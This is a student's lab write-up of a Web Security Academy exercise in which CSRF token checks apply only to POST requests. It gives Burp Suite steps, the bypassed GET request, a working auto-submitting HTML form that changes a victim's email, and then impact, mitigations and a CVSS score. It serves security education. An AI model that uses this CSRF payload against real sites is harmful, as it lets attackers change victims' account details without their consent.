# CSRF Where Token Validation Depends on Request Method

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application attempts to protect against Cross-Site Request Forgery (CSRF) attacks by validating a CSRF token. However, the validation is only enforced for specific HTTP request methods.

The email change functionality correctly validates the CSRF token when requests are sent using the POST method. However, when the same functionality is accessed using a GET request, the CSRF token validation is bypassed entirely.

An attacker can exploit this inconsistency by forcing a victim's browser to send a forged GET request, resulting in unauthorized modification of the victim's email address.

---

## Steps to Exploit

1. Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

2. Navigate to the email update functionality.
3. Submit an email change request.
4. Intercept the request using Burp Suite.
5. Observe that modifying the CSRF token causes the POST request to be rejected.
6. Send the request to Burp Repeater.
7. Use **Change Request Method** to convert the request from POST to GET.
8. Observe that the application no longer validates the CSRF token.
9. Create a CSRF Proof-of-Concept that submits a GET request.
10. Upload the exploit to the exploit server.
11. Deliver the exploit to the victim.
12. The victim's email address is changed successfully, solving the lab.

---

## Proof of Concept

![alt text](image-1.png)


### Original Request

```http
POST /my-account/change-email HTTP/1.1

email=wiener@normal-user.net
csrf=VALID_TOKEN
```

### Bypassed Request

```http
GET /my-account/change-email?email=attacker@web-security-academy.net HTTP/1.1
```

### CSRF Exploit

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="attacker@web-security-academy.net">
</form>

<script>
    document.forms[0].submit();
</script>
```

### Attack Flow

1. Victim is authenticated to the application.
2. Victim visits the attacker-controlled page.
3. The browser automatically submits the GET request.
4. The application processes the request without validating a CSRF token.
5. The victim's email address is updated.

### Result

```text
Victim's email address changed without authorization.
```

---

## Impact

- Unauthorized modification of account information.
- Increased risk of account takeover.
- Bypass of existing CSRF protection mechanisms.
- Loss of integrity of user account data.
- Potential abuse of authenticated user sessions.
- Exposure to additional CSRF-based attacks.

---

## Mitigation / Remediation

1. Enforce CSRF token validation on all state-changing requests.
2. Reject state-changing operations performed through GET requests.
3. Validate Origin and Referer headers.
4. Implement SameSite cookie protections.
5. Require re-authentication for sensitive account changes.
6. Ensure security controls are applied consistently across all HTTP methods.
7. Perform regular security reviews of authorization and CSRF controls.

---

## CVSS Score

**CVSS v3.1 Score: 6.5 (Medium)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely via a malicious webpage)

**Attack Complexity:** Low (Simple request manipulation)

**Privileges Required:** None (No attacker privileges required)

**User Interaction:** Required (Victim must visit attacker-controlled content)

**Scope:** Unchanged (Impact remains within the vulnerable application)

**Confidentiality Impact:** None (No direct disclosure of sensitive information)

**Integrity Impact:** High (Unauthorized modification of account data)

**Availability Impact:** None (No service disruption observed)

---

## Conclusion

The application implements CSRF protection inconsistently by validating tokens only for specific HTTP methods. By switching a protected POST request to an unprotected GET request, an attacker can bypass the CSRF defense entirely and perform unauthorized actions on behalf of authenticated users. Security controls should be enforced consistently across all request methods to prevent such bypasses.
